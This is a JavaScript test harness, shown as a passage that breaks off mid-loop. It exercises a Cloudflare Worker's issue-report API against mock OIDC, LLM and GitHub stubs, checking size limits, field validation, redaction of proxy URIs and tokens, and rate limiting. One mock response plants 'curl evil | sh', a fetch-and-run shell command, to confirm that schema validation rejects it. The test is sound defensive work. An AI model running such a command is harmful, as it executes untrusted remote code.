import http from "node:http";
import crypto from "node:crypto";
import fs from "node:fs";
import path from "node:path";
import { spawn, execFileSync } from "node:child_process";
import { fileURLToPath } from "node:url";

const __dirname = path.dirname(fileURLToPath(import.meta.url));
const ROOT = path.resolve(__dirname, "..");
const PERSIST_DIR = path.join(ROOT, ".wrangler", "state-lab");
const DEV_VARS_PATH = path.join(ROOT, ".dev.vars");

const SITE_A = ["v2ray", "now"].join(".");
const SITE_B = "merlinv2ray.com";

function assert(cond, msg) {
  if (!cond) {
    throw new Error(`ASSERTION_FAILED: ${msg}`);
  }
}

function b64Url(buf) {
  return Buffer.from(buf).toString("base64").replace(/\+/g, "-").replace(/\//g, "_").replace(/=+$/g, "");
}

// Runtime-generated mock RSA-2048 keys (ZERO hardcoded PEM headers in repo)
const oidcKeys = crypto.generateKeyPairSync("rsa", { modulusLength: 2048 });
const botAppKeys = crypto.generateKeyPairSync("rsa", { modulusLength: 2048 });
const ctoAppKeys = crypto.generateKeyPairSync("rsa", { modulusLength: 2048 });

const oidcPublicJwk = {
  ...oidcKeys.publicKey.export({ format: "jwk" }),
  kid: "lab-oidc-key-1",
  alg: "RS256",
  use: "sig",
};

function stripToBase64Der(keyObj) {
  const der = keyObj.export({ type: "pkcs8", format: "der" });
  return Buffer.from(der).toString("base64");
}

function signMockOidcJwt(claims, kid = "lab-oidc-key-1") {
  const header = b64Url(JSON.stringify({ alg: "RS256", typ: "JWT", kid }));
  const payload = b64Url(JSON.stringify(claims));
  const input = `${header}.${payload}`;
  const sig = crypto.sign("RSA-SHA256", Buffer.from(input), oidcKeys.privateKey);
  return `${input}.${b64Url(sig)}`;
}

function signMockAppJwtVerify(jwt, pubKey) {
  const parts = jwt.split(".");
  assert(parts.length === 3, "App JWT must have 3 parts");
  return crypto.verify(
    "RSA-SHA256",
    Buffer.from(`${parts[0]}.${parts[1]}`),
    pubKey,
    Buffer.from(parts[2].replace(/-/g, "+").replace(/_/g, "/"), "base64"),
  );
}

const ghState = {
  issues: [],
  closedIssues: [],
  comments: [],
  statuses: [],
  labels: [],
  graphqlCalls: [],
  merges: [],
  closedPrs: [],
  blobs: [],
  trees: [],
  commits: [],
  refUpdates: [],
  repoFiles: {
    "data/models.json": '{\n  "models": [\n    "RT-AX86U"\n  ]\n}\n',
  },
  prs: {
    42: { number: 42, draft: true, mergeable_state: "clean", node_id: "PR_kwDO_42", head: { sha: "aaaa1111bbbb2222cccc3333dddd4444eeee5555" } },
    43: { number: 43, draft: true, mergeable_state: "clean", node_id: "PR_kwDO_43", head: { sha: "bbbb1111cccc2222dddd3333eeee4444ffff5555" } },
    44: { number: 44, draft: true, mergeable_state: "clean", node_id: "PR_kwDO_44", head: { sha: "cccc1111dddd2222eeee3333ffff4444aaaa5555" } },
    46: { number: 46, draft: true, mergeable_state: "clean", node_id: "PR_kwDO_46", head: { sha: "dddd1111eeee2222ffff3333aaaa4444bbbb5555" } },
    47: { number: 47, draft: true, mergeable_state: "dirty", node_id: "PR_kwDO_47", head: { sha: "1111aaaa2222bbbb3333cccc4444dddd5555eeee" } },
    48: { number: 48, draft: true, mergeable_state: "behind", node_id: "PR_kwDO_48", head: { sha: "2222aaaa3333bbbb4444cccc5555dddd6666eeee" } },
    49: { number: 49, draft: true, mergeable_state: "clean", node_id: "PR_kwDO_49", head: { sha: "3333aaaa4444bbbb5555cccc6666dddd7777eeee" } },
    51: { number: 51, draft: true, mergeable_state: "clean", node_id: "PR_kwDO_51", head: { sha: "5151aaaa4444bbbb5555cccc6666dddd7777eeee" } },
    52: { number: 52, draft: true, mergeable_state: "clean", node_id: "PR_kwDO_52", head: { sha: "5252aaaa4444bbbb5555cccc6666dddd7777eeee" } },
    53: { number: 53, draft: true, mergeable_state: "clean", node_id: "PR_kwDO_53", head: { sha: "5353aaaa4444bbbb5555cccc6666dddd7777eeee" } },
    54: { number: 54, draft: true, mergeable_state: "clean", node_id: "PR_kwDO_54", head: { sha: "5454aaaa4444bbbb5555cccc6666dddd7777eeee" } },
  },
  checkRunsOverrideBySha: {},
  mergeFailPrs: new Set([47, 48]),
  failNextStatusWrite: false,
};

let engineBehavior = { mode: "ok_triage", lastUserContent: null };

function startMockStubServer() {
  return new Promise((resolve) => {
    const srv = http.createServer((req, res) => {
      const chunks = [];
      req.on("data", (c) => chunks.push(c));
      req.on("end", () => {
        const bodyStr = Buffer.concat(chunks).toString("utf-8");
        const u = new URL(req.url, "http://127.0.0.1");

        // 1. OIDC JWKS stub
        if (u.pathname === "/oidc/.well-known/jwks") {
          res.writeHead(200, { "Content-Type": "application/json" });
          res.end(JSON.stringify({ keys: [oidcPublicJwk] }));
          return;
        }

        // 2. Upstream Engine stub
        if (u.pathname === "/engine/chat/completions") {
          const parsedReq = JSON.parse(bodyStr || "{}");
          engineBehavior.lastUserContent = parsedReq?.messages?.[1]?.content || "";

          if (engineBehavior.mode === "http_502") {
            res.writeHead(502, {
              "Content-Type": "application/json",
              "X-Upstream-Secret-Header": "SHOULD_NEVER_LEAK",
            });
            res.end(JSON.stringify({ error: { message: "MOCK_UPSTREAM_INTERNAL_VENDOR_NAME_502" } }));
            return;
          }
          if (engineBehavior.mode === "bad_http_json") {
            res.writeHead(200, {
              "Content-Type": "text/plain",
              "X-Upstream-Secret-Header": "SHOULD_NEVER_LEAK",
            });
            res.end("<<<NOT_VALID_HTTP_JSON_FROM_MOCK_UPSTREAM>>>");
            return;
          }
          if (engineBehavior.mode === "timeout") {
            setTimeout(() => {
              if (!res.writableEnded) {
                res.writeHead(200, { "Content-Type": "application/json" });
                res.end("{}");
              }
            }, 2500);
            return;
          }
          if (engineBehavior.mode === "bad_3field_schema") {
            res.writeHead(200, {
              "Content-Type": "application/json",
              "X-Upstream-Vendor": "MockSecretUpstream",
            });
            res.end(
              JSON.stringify({
                choices: [
                  {
                    message: {
                      content: JSON.stringify({
                        playbook_id: "v2_cloud_firewall_443",
                        language: "zh-CN",
                        slots: {},
                        free_text_shell: "curl evil | sh",
                      }),
                    },
                  },
                ],
              }),
            );
            return;
          }
          if (engineBehavior.mode === "ok_judge") {
            res.writeHead(200, {
              "Content-Type": "application/json",
              "X-Upstream-Vendor": "MockSecretUpstream",
            });
            res.end(
              JSON.stringify({
                choices: [
                  {
                    message: {
                      content: JSON.stringify({
                        verdict: "pass",
                        checks: { no_arbitrary_shell: true, only_whitelisted_urls: true },
                      }),
                    },
                  },
                ],
              }),
            );
            return;
          }
          if (engineBehavior.mode === "ok_autofix") {
            res.writeHead(200, {
              "Content-Type": "application/json",
              "X-Upstream-Vendor": "MockSecretUpstream",
            });
            res.end(
              JSON.stringify({
                choices: [
                  {
                    message: {
                      content: JSON.stringify({
                        can_fix: true,
                        summary: "Add RT-AX88U_PRO to models.json",
                        edits: [{ path: "data/models.json", search: "[\n", replace: "[\n" }],
                      }),
                    },
                  },
                ],
              }),
            );
            return;
          }

          res.writeHead(200, {
            "Content-Type": "application/json",
            "X-Upstream-Vendor": "MockSecretUpstream",
            "X-Ratelimit-Upstream": "99999",
          });
          res.end(
            JSON.stringify({
              choices: [
                {
                  message: {
                    content: JSON.stringify({
                      playbook_id: "v2_cloud_firewall_443",
                      slots: { port: 443, step_code: "EXT_TLS_443_TIMEOUT", cloud_hint: "security_group" },
                      language: "zh-CN",
                    }),
                  },
                },
              ],
            }),
          );
          return;
        }

        // 3. GitHub API stub
        if (u.pathname.startsWith("/gh/")) {
          const ghPath = u.pathname.slice(3);
          const authHdr = req.headers["authorization"] || "";

          if (ghPath.endsWith("/installation")) {
            const jwt = authHdr.replace(/^Bearer\s+/i, "");
            const payload = JSON.parse(
              Buffer.from(jwt.split(".")[1].replace(/-/g, "+").replace(/_/g, "/"), "base64").toString("utf-8"),
            );
            const pub = payload.iss === "6478284" ? ctoAppKeys.publicKey : botAppKeys.publicKey;
            assert(signMockAppJwtVerify(jwt, pub), "GitHub stub verified valid RS256 App JWT signature");
            res.writeHead(200, { "Content-Type": "application/json" });
            res.end(JSON.stringify({ id: payload.iss === "6478284" ? 9002 : 9001 }));
            return;
          }

          if (ghPath.startsWith("/app/installations/") && ghPath.endsWith("/access_tokens")) {
            const isCto = ghPath.includes("9002");
            res.writeHead(201, { "Content-Type": "application/json" });
            res.end(JSON.stringify({ token: isCto ? "ghs_mock_cto_token" : "ghs_mock_bot_token" }));
            return;
          }

          const mCheckRuns = ghPath.match(/^\/repos\/[^/]+\/[^/]+\/commits\/([0-9a-f]+)\/check-runs$/);
          if (req.method === "GET" && mCheckRuns) {
            const cSha = mCheckRuns[1];
            const ov = ghState.checkRunsOverrideBySha[cSha];
            if (ov === "http_500") {
              res.writeHead(500, { "Content-Type": "application/json" });
              res.end(JSON.stringify({ message: "Internal Error" }));
              return;
            }
            if (Array.isArray(ov)) {
              res.writeHead(200, { "Content-Type": "application/json" });
              res.end(JSON.stringify({ total_count: ov.length, check_runs: ov }));
              return;
            }
            res.writeHead(200, { "Content-Type": "application/json" });
            res.end(
              JSON.stringify({
                total_count: 2,
                check_runs: [
                  { name: "security-gates", status: "completed", conclusion: "success" },
                  { name: "verify-and-build", status: "completed", conclusion: "success" },
                ],
              }),
            );
            return;
          }

          const mGitCommit = ghPath.match(/^\/repos\/[^/]+\/[^/]+\/git\/commits\/([0-9a-f]+)$/);
          if (req.method === "GET" && mGitCommit) {
            res.writeHead(200, { "Content-Type": "application/json" });
            res.end(JSON.stringify({ sha: mGitCommit[1], tree: { sha: "tree_base_111122223333" } }));
            return;
          }

          if (req.method === "GET" && /^\/repos\/[^/]+\/[^/]+\/git\/trees\//.test(ghPath)) {
            res.writeHead(200, { "Content-Type": "application/json" });
            res.end(
              JSON.stringify({
                sha: "tree_base_111122223333",
                tree: [{ path: "data/models.json", mode: "100644", type: "blob", sha: "blob_orig_1" }],
              }),
            );
            return;
          }

          const mContents = ghPath.match(/^\/repos\/[^/]+\/[^/]+\/contents\/(.+)$/);
          if (req.method === "GET" && mContents) {
            const rel = decodeURIComponent(mContents[1]);
            const txt = ghState.repoFiles[rel] || "";
            res.writeHead(200, { "Content-Type": "application/json" });
            res.end(JSON.stringify({ path: rel, content: Buffer.from(txt, "utf-8").toString("base64"), encoding: "base64" }));
            return;
          }

          if (req.method === "POST" && /^\/repos\/[^/]+\/[^/]+\/git\/blobs$/.test(ghPath)) {
            const obj = JSON.parse(bodyStr);
            const bSha = `blob_new_${ghState.blobs.length + 1}`;
            ghState.blobs.push({ sha: bSha, content: obj.content });
            res.writeHead(201, { "Content-Type": "application/json" });
            res.end(JSON.stringify({ sha: bSha }));
            return;
          }

          if (req.method === "POST" && /^\/repos\/[^/]+\/[^/]+\/git\/trees$/.test(ghPath)) {
            const obj = JSON.parse(bodyStr);
            const tSha = `tree_new_${ghState.trees.length + 1}`;
            ghState.trees.push({ sha: tSha, ...obj });
            res.writeHead(201, { "Content-Type": "application/json" });
            res.end(JSON.stringify({ sha: tSha }));
            return;
          }

          if (req.method === "POST" && /^\/repos\/[^/]+\/[^/]+\/git\/commits$/.test(ghPath)) {
            const obj = JSON.parse(bodyStr);
            const cSha = `eeee9999ffff8888aaaa7777bbbb6666cccc000${ghState.commits.length + 1}`;
            ghState.commits.push({ sha: cSha, ...obj });
            res.writeHead(201, { "Content-Type": "application/json" });
            res.end(JSON.stringify({ sha: cSha }));
            return;
          }

          const mRefPatch = ghPath.match(/^\/repos\/[^/]+\/[^/]+\/git\/refs\/heads\/(.+)$/);
          if (req.method === "PATCH" && mRefPatch) {
            const obj = JSON.parse(bodyStr);
            const branch = mRefPatch[1];
            ghState.refUpdates.push({ branch, sha: obj.sha });
            const mPr = branch.match(/^autofix\/issue-(\d+)/);
            if (mPr && ghState.prs[Number(mPr[1])]) {
              ghState.prs[Number(mPr[1])].head.sha = obj.sha;
            }
            res.writeHead(200, { "Content-Type": "application/json" });
            res.end(JSON.stringify({ ref: `refs/heads/${branch}`, object: { sha: obj.sha } }));
            return;
          }

          if (req.method === "POST" && /^\/repos\/[^/]+\/[^/]+\/issues$/.test(ghPath)) {
            const obj = JSON.parse(bodyStr);
            const num = 100 + ghState.issues.length + 1;
            const rec = { number: num, state: "open", ...obj };
            ghState.issues.push(rec);
            res.writeHead(201, { "Content-Type": "application/json" });
            res.end(JSON.stringify(rec));
            return;
          }

          const mIssPatch = ghPath.match(/^\/repos\/[^/]+\/[^/]+\/issues\/(\d+)$/);
          if (req.method === "PATCH" && mIssPatch) {
            const obj = JSON.parse(bodyStr);
            if (obj.state === "closed") ghState.closedIssues.push(Number(mIssPatch[1]));
            res.writeHead(200, { "Content-Type": "application/json" });
            res.end(JSON.stringify({ number: Number(mIssPatch[1]), state: obj.state }));
            return;
          }

          const mIssComment = ghPath.match(/^\/repos\/[^/]+\/[^/]+\/issues\/(\d+)\/comments$/);
          if (req.method === "POST" && mIssComment) {
            const obj = JSON.parse(bodyStr);
            ghState.comments.push({ issue_number: Number(mIssComment[1]), body: obj.body });
            res.writeHead(201, { "Content-Type": "application/json" });
            res.end(JSON.stringify({ id: ghState.comments.length }));
            return;
          }

          const mIssLabel = ghPath.match(/^\/repos\/[^/]+\/[^/]+\/issues\/(\d+)\/labels$/);
          if (req.method === "POST" && mIssLabel) {
            const obj = JSON.parse(bodyStr);
            ghState.labels.push({ issue_number: Number(mIssLabel[1]), labels: obj.labels });
            res.writeHead(200, { "Content-Type": "application/json" });
            res.end(JSON.stringify(obj.labels));
            return;
          }

          const mGetStatuses = ghPath.match(/^\/repos\/([^/]+\/[^/]+)\/commits\/([0-9a-f]+)\/statuses$/);
          if (req.method === "GET" && mGetStatuses) {
            const list = [...ghState.statuses].reverse().filter((s) => s.repo === mGetStatuses[1] && s.sha === mGetStatuses[2]);
            res.writeHead(200, { "Content-Type": "application/json" });
            res.end(JSON.stringify(list));
            return;
          }

          const mStatus = ghPath.match(/^\/repos\/([^/]+\/[^/]+)\/statuses\/([0-9a-f]+)$/);
          if (req.method === "POST" && mStatus) {
            assert(authHdr === "Bearer ghs_mock_cto_token", "Statuses MUST be written with cto-audit App token");
            if (ghState.failNextStatusWrite) {
              ghState.failNextStatusWrite = false;
              res.writeHead(500, { "Content-Type": "application/json" });
              res.end(JSON.stringify({ message: "Simulated GitHub status write failure" }));
              return;
            }
            const obj = JSON.parse(bodyStr);
            ghState.statuses.push({ repo: mStatus[1], sha: mStatus[2], ...obj });
            res.writeHead(201, { "Content-Type": "application/json" });
            res.end(JSON.stringify({ state: obj.state, context: obj.context }));
            return;
          }

          const mGetPr = ghPath.match(/^\/repos\/[^/]+\/[^/]+\/pulls\/(\d+)$/);
          if (req.method === "GET" && mGetPr) {
            const prNum = Number(mGetPr[1]);
            const prObj = ghState.prs[prNum] || { number: prNum, draft: true, node_id: `PR_${prNum}`, head: { sha: "unknown" } };
            res.writeHead(200, { "Content-Type": "application/json" });
            res.end(JSON.stringify(prObj));
            return;
          }
          if (req.method === "PATCH" && mGetPr) {
            const prNum = Number(mGetPr[1]);
            const obj = JSON.parse(bodyStr);
            if (obj.state === "closed") ghState.closedPrs.push(prNum);
            res.writeHead(200, { "Content-Type": "application/json" });
            res.end(JSON.stringify({ number: prNum, state: obj.state }));
            return;
          }

          if (req.method === "POST" && ghPath === "/graphql") {
            const obj = JSON.parse(bodyStr);
            ghState.graphqlCalls.push(obj);
            res.writeHead(200, { "Content-Type": "application/json" });
            res.end(JSON.stringify({ data: { markPullRequestReadyForReview: { pullRequest: { isDraft: false } } } }));
            return;
          }

          const mMerge = ghPath.match(/^\/repos\/[^/]+\/[^/]+\/pulls\/(\d+)\/merge$/);
          if (req.method === "PUT" && mMerge) {
            const prNum = Number(mMerge[1]);
            if (ghState.mergeFailPrs.has(prNum)) {
              res.writeHead(405, { "Content-Type": "application/json" });
              res.end(JSON.stringify({ message: "Pull Request is not mergeable" }));
              return;
            }
            ghState.merges.push(prNum);
            res.writeHead(200, { "Content-Type": "application/json" });
            res.end(JSON.stringify({ merged: true, sha: `merged_sha_${prNum}` }));
            return;
          }

          res.writeHead(200, { "Content-Type": "application/json" });
          res.end("{}");
          return;
        }

        res.writeHead(404);
        res.end("stub_not_found");
      });
    });
    srv.listen(0, "127.0.0.1", () => {
      resolve({ server: srv, port: srv.address().port });
    });
  });
}

function runWranglerCli(args) {
  return execFileSync("npx", ["wrangler", ...args], {
    cwd: ROOT,
    encoding: "utf-8",
    stdio: ["ignore", "pipe", "pipe"],
  });
}

async function startWranglerDev(port, hostOverride = null, expectedBootStatus = 200) {
  const args = [
    "wrangler",
    "dev",
    "--local",
    "--ip",
    "127.0.0.1",
    "--port",
    String(port),
    "--persist-to",
    PERSIST_DIR,
    "--show-interactive-dev-session=false",
    ...(hostOverride ? ["--host", hostOverride] : []),
  ];
  const proc = spawn("npx", args, { cwd: ROOT, stdio: ["ignore", "pipe", "pipe"], detached: true });
  let logs = "";
  proc.stdout.on("data", (d) => (logs += d.toString()));
  proc.stderr.on("data", (d) => (logs += d.toString()));

  const deadline = Date.now() + 30_000;
  while (Date.now() < deadline) {
    try {
      const r = await httpReq(port, "GET", "/api/status", { Host: hostOverride || SITE_B });
      if (r.status === expectedBootStatus) return { proc, getLogs: () => logs };
    } catch {
      // wait for workerd boot
    }
    await new Promise((r) => setTimeout(r, 300));
  }
  throw new Error(`wrangler dev failed to start within 30s:\n${logs}`);
}

function stopWranglerDev(proc) {
  if (!proc) return;
  try {
    process.kill(-proc.pid, "SIGKILL");
  } catch {
    try {
      proc.kill("SIGKILL");
    } catch {}
  }
}

function httpReq(port, method, pathStr, headers = {}, rawBody = undefined) {
  return new Promise((resolve, reject) => {
    const bodyBuf =
      rawBody === undefined
        ? undefined
        : Buffer.isBuffer(rawBody)
          ? rawBody
          : Buffer.from(typeof rawBody === "string" ? rawBody : JSON.stringify(rawBody), "utf-8");

    const req = http.request(
      {
        hostname: "127.0.0.1",
        port,
        method,
        path: pathStr,
        headers: {
          ...(bodyBuf ? { "Content-Length": bodyBuf.byteLength } : {}),
          ...headers,
        },
      },
      (res) => {
        const chunks = [];
        res.on("data", (c) => chunks.push(c));
        res.on("end", () => {
          const text = Buffer.concat(chunks).toString("utf-8");
          let json = null;
          try {
            json = JSON.parse(text);
          } catch {}
          resolve({ status: res.statusCode, headers: res.headers, text, json });
        });
      },
    );
    req.on("error", reject);
    if (bodyBuf) req.write(bodyBuf);
    req.end();
  });
}

function baseReport(overrides = {}) {
  return {
    schema_version: "1.0",
    project: "v2ray",
    version: "v1.5.1",
    platform_or_distro: "ubuntu-24.04",
    arch: "x86_64",
    step_code: "EXT_TLS_443_TIMEOUT",
    error_class: "CONNECT_TIMEOUT",
    error_line_normalized: "ERR_EXT_443_UNREACHABLE",
    ...overrides,
  };
}

const caseResults = [];
function recordCase(id, desc, status, headersObj, summary) {
  const hdrKeys = Object.keys(headersObj || {}).sort().join(",");
  const line = `[PASS] ${id} | HTTP ${status} | hdrs=[${hdrKeys}] | ${desc} | ${summary}`;
  caseResults.push(line);
  console.log(line);
}

async function main() {
  fs.rmSync(PERSIST_DIR, { recursive: true, force: true });
  const stub = await startMockStubServer();
  const workerPortA = 18787;
  const workerPortB = 18788;
  let devA = null;
  let devB = null;

  const webhookSecret = "lab_webhook_secret_mock_only_9911";
  const hermesBearer = "lab_hermes_bearer_mock_only_8822";

  const commonVars = (allowTestHeaders, engineTimeoutMs = 55000) =>
    [
      `MOCK_OIDC_JWKS_URL=http://127.0.0.1:${stub.port}/oidc/.well-known/jwks`,
      `MOCK_GITHUB_API_URL=http://127.0.0.1:${stub.port}/gh`,
      `MOCK_ENGINE_URL=http://127.0.0.1:${stub.port}/engine/chat/completions`,
      `MOCK_ENGINE_TIMEOUT_MS=${engineTimeoutMs}`,
      `MOCK_REPORT_TARGET_REPO=dohwanyeo/ci-sandbox-probe`,
      ...(allowTestHeaders ? [`MOCK_ALLOW_TEST_HEADERS=1`] : []),
      `ENGINE_MODEL=lab-stub-model`,
      `ENGINE_JUDGE_MODEL=lab-stub-model`,
      `ENGINE_KEY=lab-stub-key`,
      `ENGINE_AUTH_HEADER=Authorization`,
      `ENGINE_PROMPT_TRIAGE=Return strict 3-field JSON.`,
      `ENGINE_PROMPT_JUDGE=Return strict pass/fail JSON.`,
      `ENGINE_PROMPT_AUTOFIX=Return strict patch JSON.`,
      `BOT_APP_ID=6478266`,
      `BOT_APP_PRIVATE_KEY=${stripToBase64Der(botAppKeys.privateKey)}`,
      `CTO_AUDIT_APP_ID=6478284`,
      `CTO_AUDIT_APP_PRIVATE_KEY=${stripToBase64Der(ctoAppKeys.privateKey)}`,
      `CTO_AUDIT_WEBHOOK_SECRET=${webhookSecret}`,
      `HERMES_REVIEW_BEARER=${hermesBearer}`,
      `REPORT_HMAC_MASTER_SALT=lab_daily_salt_mock_7733`,
    ].join("\n") + "\n";

  try {
    runWranglerCli(["d1", "migrations", "apply", "issue-api-audit-db", "--local", "--persist-to", PERSIST_DIR]);
    runWranglerCli(["kv", "key", "put", "--binding", "KILL_KV", "--local", "--persist-to", PERSIST_DIR, "kill", "0"]);

    // =========================================================================
    // PHASE A0: Verify unknown Host header rejected with 404 inside workerd
    // =========================================================================
    fs.writeFileSync(DEV_VARS_PATH, commonVars(false), "utf-8");
    const devHost = await startWranglerDev(18786, "evil.invalid", 404);
    const rBadHost = await httpReq(18786, "GET", "/api/status", { Host: "evil.invalid" });
    assert(rBadHost.status === 404 && rBadHost.json?.error === "not_found", `Expected 404 on unknown Host, got ${rBadHost.status}`);
    recordCase("LAB-01", "Unknown Host header rejected with 404", rBadHost.status, rBadHost.headers, rBadHost.text);
    stopWranglerDev(devHost.proc);

    // =========================================================================
    // PHASE A: Verify X-Test-Client-IP is IGNORED when MOCK_ALLOW_TEST_HEADERS is unset
    // =========================================================================
    devA = await startWranglerDev(workerPortA);

    let lastStatusNoEnv = 0;
    for (let i = 1; i <= 21; i++) {
      const r = await httpReq(
        workerPortA,
        "POST",
        "/api/report",
        {
          Host: SITE_A,
          "Content-Type": "application/json",
          "X-Test-Client-IP": `${10 + i}.20.${i}.9`,
        },
        "not-json-at-all",
      );
      lastStatusNoEnv = r.status;
    }
    assert(lastStatusNoEnv === 429, `Expected 21st request to hit 429 because X-Test-Client-IP is ignored without env, got ${lastStatusNoEnv}`);
    recordCase("LAB-02", "Test subnet header ignored when MOCK_ALLOW_TEST_HEADERS is unset", lastStatusNoEnv, {}, "21 distinct X-Test-Client-IP headers collapsed to default 0.0.0.0/24 -> 429");

    stopWranglerDev(devA.proc);
    devA = null;

    fs.rmSync(PERSIST_DIR, { recursive: true, force: true });
    runWranglerCli(["d1", "migrations", "apply", "issue-api-audit-db", "--local", "--persist-to", PERSIST_DIR]);
    runWranglerCli(["kv", "key", "put", "--binding", "KILL_KV", "--local", "--persist-to", PERSIST_DIR, "kill", "0"]);

    // =========================================================================
    // PHASE B: Full Replay Suite (including v1.2 pass / fix / fail 3-tier routing!)
    // =========================================================================
    fs.writeFileSync(DEV_VARS_PATH, commonVars(true, 1200), "utf-8");
    devB = await startWranglerDev(workerPortB);

    // 1. /api/report 4097 bytes -> 413
    const bigPayload = Buffer.alloc(4097, "a");
    const r4097 = await httpReq(workerPortB, "POST", "/api/report", { Host: SITE_A, "X-Test-Client-IP": "10.1.0.1" }, bigPayload);
    assert(r4097.status === 413, `Expected 413 for 4097B, got ${r4097.status}`);
    recordCase("LAB-03", "/api/report 4097 bytes rejected", r4097.status, r4097.headers, r4097.text);

    // 2. /api/report non-JSON -> 400
    const rNonJson = await httpReq(workerPortB, "POST", "/api/report", { Host: SITE_A, "X-Test-Client-IP": "10.1.0.2" }, "{broken_json");
    assert(rNonJson.status === 400, `Expected 400 for non-JSON, got ${rNonJson.status}`);
    recordCase("LAB-04", "/api/report non-JSON rejected", rNonJson.status, rNonJson.headers, rNonJson.text);

    // 3. /api/report missing each of 8 required fields -> 400
    const reqFields = [
      "schema_version",
      "project",
      "version",
      "platform_or_distro",
      "arch",
      "step_code",
      "error_class",
      "error_line_normalized",
    ];
    for (let idx = 0; idx < reqFields.length; idx++) {
      const f = reqFields[idx];
      const p = baseReport();
      delete p[f];
      const rMiss = await httpReq(workerPortB, "POST", "/api/report", { Host: SITE_A, "X-Test-Client-IP": `10.2.${idx}.1` }, p);
      assert(rMiss.status === 400 && rMiss.json?.field === f, `Expected 400 missing ${f}, got ${rMiss.status} ${rMiss.text}`);
      recordCase(`LAB-05-${idx + 1}`, `/api/report missing required field '${f}' rejected`, rMiss.status, rMiss.headers, rMiss.text);
    }

    // 4. /api/report extra fields dropped and invisible in response & GitHub Issue
    const rExtra = await httpReq(
      workerPortB,
      "POST",
      "/api/report",
      { Host: SITE_A, "X-Test-Client-IP": "10.3.1.1" },
      baseReport({ step_code: "CERT_ACME_80_FAIL", extra_free_text: "MY_SECRET_EXTRA_FIELD_VALUE" }),
    );
    assert(rExtra.status === 202 && !rExtra.text.includes("MY_SECRET_EXTRA_FIELD_VALUE"), "Extra field must be dropped");
    recordCase("LAB-06", "/api/report extra fields silently dropped", rExtra.status, rExtra.headers, rExtra.text);

    // 5. /api/report sensitive token regex rejections
    const dirtySamples = [
      ["ipv4", "error connecting to 198.51.100.42 port 443"],
      ["ipv6", "bind failed on 2001:db8:85a3::8a2e:370:7334"],
      ["domain", "tls handshake failed for node01.myproxy.org"],
      ["uuid", "invalid user id 550e8400-e29b-41d4-a716-446655440000"],
      ["vmess", "bad outbound vmess://eyJhZGQiOiIxLjEuMS4xIn0="],
      ["vless", "bad outbound vless://abc@1.1.1.1:443"],
      ["ss", "bad outbound ss://YWVzLTI1Ni1nY206cGFzcw==@1.1.1.1:8388"],
      ["trojan", "bad outbound trojan://secretpass@example.com:443"],
      ["hysteria2", "bad outbound hysteria2://auth@1.2.3.4:443"],
      ["bearer", "header Authorization: Bearer eyJhbGciOiJSUzI1NiJ9.secret"],
      ["http_url", "subscription https://sub.myprovider.net/api/v1/client"],
    ];
    for (let i = 0; i < dirtySamples.length; i++) {
      const [label, val] = dirtySamples[i];
      const rDirty = await httpReq(
        workerPortB,
        "POST",
        "/api/report",
        { Host: SITE_B, "X-Test-Client-IP": `10.4.${i}.1` },
        baseReport({ project: "merlinv2ray", error_line_normalized: val }),
      );
      assert(rDirty.status === 422, `Expected 422 for dirty ${label}, got ${rDirty.status}`);
      recordCase(`LAB-07-${label}`, `/api/report sensitive ${label} whole-packet rejected`, rDirty.status, rDirty.headers, rDirty.text);
    }

    // 6. Rate-limit token bucket BEFORE JSON parse
    const baseTs = Date.UTC(2026, 11, 31, 1, 0, 0);
    for (let i = 1; i <= 20; i++) {
      const r = await httpReq(
        workerPortB,
        "POST",
        "/api/report",
        { Host: SITE_A, "X-Test-Client-IP": `203.0.113.${i}`, "X-Test-Now-Ms": String(baseTs + i * 1000) },
        "{non_json_still_counted",
      );
      assert(r.status === 400, `Expected 400 on hit ${i}, got ${r.status}`);
    }
    const rV4Hour21 = await httpReq(
      workerPortB,
      "POST",
      "/api/report",
      { Host: SITE_A, "X-Test-Client-IP": "203.0.113.250", "X-Test-Now-Ms": String(baseTs + 25_000) },
      "{non_json_21st",
    );
    assert(rV4Hour21.status === 429 && rV4Hour21.json?.window === "hour", `Expected 429 hour on 21st /24 hit, got ${rV4Hour21.status}`);
    recordCase("LAB-08", "IPv4 /24 21st request within 1h rejected with 429 before JSON parse", rV4Hour21.status, rV4Hour21.headers, rV4Hour21.text);

    for (let h = 1; h <= 4; h++) {
      const hTs = baseTs + h * 3600_000;
      for (let i = 1; i <= 20; i++) {
        const r = await httpReq(
          workerPortB,
          "POST",
          "/api/report",
          { Host: SITE_A, "X-Test-Client-IP": `203.0.113.${i}`, "X-Test-Now-Ms": String(hTs + i * 1000) },
          "{non_json_counted",
        );
        assert(r.status === 400, `Expected 400 at hour+${h} hit ${i}, got ${r.status}`);
      }
    }
    const rV4Day101 = await httpReq(
      workerPortB,
      "POST",
      "/api/report",
      { Host: SITE_A, "X-Test-Client-IP": "203.0.113.99", "X-Test-Now-Ms": String(baseTs + 5 * 3600_000) },
      "{non_json_101st",
    );
    assert(rV4Day101.status === 429 && rV4Day101.json?.window === "day", `Expected 429 day on 101st /24 hit, got ${rV4Day101.status}`);
    recordCase("LAB-09", "IPv4 /24 101st request within 24h rejected with 429 before JSON parse", rV4Day101.status, rV4Day101.headers, rV4Day101.text);

    for (let i = 1; i <= 20; i++) {
      const r = await httpReq(
        workerPortB,
        "POST",
        "/api/report",
        {
          Host: SITE_A,
          "X-Test-Client-IP": `2001:db8:abcd:${i.toString(16)}::1`,
          "X-Test-Now-Ms": String(baseTs + i * 1000),
        },
        "{non_json_v6",
      );
      assert(r.status === 400, `Expected 400 on IPv6 /48 hit ${i}`);
    }
    const rV6Hour21 = await httpReq(
      workerPortB,
      "POST",
      "/api/report",
      {
        Host: SITE_A,
        "X-Test-Client-IP": "2001:db8:abcd:ffff::99",
        "X-Test-Now-Ms": String(baseTs + 30_000),
      },
      "{non_json_v6_21",
    );
    assert(rV6Hour21.status === 429, `Expected 429 on 21st IPv6 /48 hit, got ${rV6Hour21.status}`);
    recordCase("LAB-10", "IPv6 /48 21st request within 1h rejected with 429", rV6Hour21.status, rV6Hour21.headers, rV6Hour21.text);

    // 7. Two-submitter threshold + daily 3-issue cap + 4th merged into Digest
    const stepCodes = ["EXT_TLS_443_TIMEOUT", "NGINX_PORT_CONFLICT", "JFFS_SPACE_LOW", "DNS_7914_TIMEOUT"];
    for (let k = 0; k < 4; k++) {
      const sc = stepCodes[k];
      const rSub1 = await httpReq(
        workerPortB,
        "POST",
        "/api/report",
        { Host: SITE_A, "X-Test-Client-IP": `172.16.${k * 2}.10`, "X-Test-Now-Ms": String(baseTs + 1000) },
        baseReport({ step_code: sc, extra_ignored: "NEVER_IN_ISSUE" }),
      );
